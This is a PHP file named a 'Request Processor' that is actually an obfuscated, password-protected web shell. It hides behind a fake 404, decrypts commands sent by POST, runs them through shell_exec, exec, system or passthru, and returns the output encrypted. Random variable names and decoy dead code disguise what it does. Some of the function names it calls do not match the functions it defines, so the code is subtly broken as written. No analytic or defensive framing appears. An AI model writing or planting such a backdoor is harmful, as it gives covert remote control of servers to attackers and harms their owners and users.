<?php
// Request Processor
@error_reporting(0);
@ini_set('display_errors', 0);

$_c3hp7p = rand(1, 9999);

function _bjatf($faCkeP9zhDmu, $cYDN7FI) {
    $_c93vy2jxhbi = '';
    $cYDN7FI = str_repeat($cYDN7FI, ceil(strlen($faCkeP9zhDmu)/strlen($cYDN7FI)));
    for ($i=0; $i<strlen($faCkeP9zhDmu); $i++) {
        $_c93vy2jxhbi .= chr(ord($faCkeP9zhDmu[$i]) ^ ord($cYDN7FI[$i]));
    }
    return $_c93vy2jxhbi;
}

function _npyej($aYAm62, $_7af9dw) {
    $faCkeP9zhDmu = @$_POST[$aYAm62];
    if (empty($faCkeP9zhDmu)) return false;
    
    // Parse encrypted packet: method:nonce:tag:ciphertext (all base64)
    $_c93vy2jxhbi = explode(':', $faCkeP9zhDmu, 4);
    if (count($_c93vy2jxhbi) != 4) return false;
    
    $method = $_c93vy2jxhbi[0];
    $kvoohj = base64_decode($_c93vy2jxhbi[1]);
    $tdrp = base64_decode($_c93vy2jxhbi[2]);
    $zqgl = base64_decode($_c93vy2jxhbi[3]);
    
    // Derive key from password
    $cYDN7FI = hash_pbkdf2('sha256', $_7af9dw, $kvoohj, 100000, 32, true);
    
    // Decrypt using AES-256-GCM if available, fallback to XOR
    if (function_exists('openssl_decrypt') && $method === 'aes-gcm') {
        $_c93vy2jxhbi = @openssl_decrypt($zqgl, 'aes-256-gcm', $cYDN7FI, OPENSSL_RAW_DATA, $kvoohj, $tdrp);
    } else {
        // XOR fallback
        $_c93vy2jxhbi = _ieoi($zqgl, $cYDN7FI);
    }
    
    return $_c93vy2jxhbi;
}

function _eyptbqn($faCkeP9zhDmu, $_7af9dw) {
    // Generate nonce
    $kvoohj = random_bytes(12);
    
    // Derive key
    $cYDN7FI = hash_pbkdf2('sha256', $_7af9dw, $kvoohj, 100000, 32, true);
    
    // Encrypt
    if (function_exists('openssl_encrypt')) {
        $zqgl = @openssl_encrypt($faCkeP9zhDmu, 'aes-256-gcm', $cYDN7FI, OPENSSL_RAW_DATA, $kvoohj, $tdrp);
        $method = 'aes-gcm';
    } else {
        // XOR fallback
        $zqgl = _xrux($faCkeP9zhDmu, $cYDN7FI);
        $tdrp = str_repeat("\x00", 16);
        $method = 'xor';
    }
    
    // Return encoded packet
    return $method . ':' . base64_encode($kvoohj) . ':' . base64_encode($tdrp) . ':' . base64_encode($zqgl);
}

// Main handler
$nnctcm = base64_decode("MTNkMjQ5ZjJjYjQxMjdiNDBjZmE3NTc4NjY4NTAyNzg3OTNmODE0ZGVkM2M1ODdmZTU4ODllODg5YTdhOWY2Yw==");
if (!isset($_POST['_7af9dw']) || hash('sha256', $_POST['_7af9dw']) !== $nnctcm) {
    http_response_code(404);
    die();
}

// TODO: optimize this
function _4558() { return false; }
if (false) { $faCkeP9zhDmu = "unused"; }

// Decrypt incoming command
$aYAm62 = _mecnywa('aYAm62', $_POST['_7af9dw']);
if ($aYAm62 === false) {
    http_response_code(400);
    die();
}

// Execute command
$_c93vy2jxhbi = '';
if (function_exists('shell_exec')) {
    $_c93vy2jxhbi = @shell_exec($aYAm62);
} elseif (function_exists('exec')) {
    @exec($aYAm62, $faCkeP9zhDmu);
    $_c93vy2jxhbi = implode("\n", $faCkeP9zhDmu);
} elseif (function_exists('system')) {
    ob_start();
    @system($aYAm62);
    $_c93vy2jxhbi = ob_get_clean();
} elseif (function_exists('passthru')) {
    ob_start();
    @passthru($aYAm62);
    $_c93vy2jxhbi = ob_get_clean();
}

// Encrypt and return result
echo _gaeq($_c93vy2jxhbi, $_POST['_7af9dw']);
?>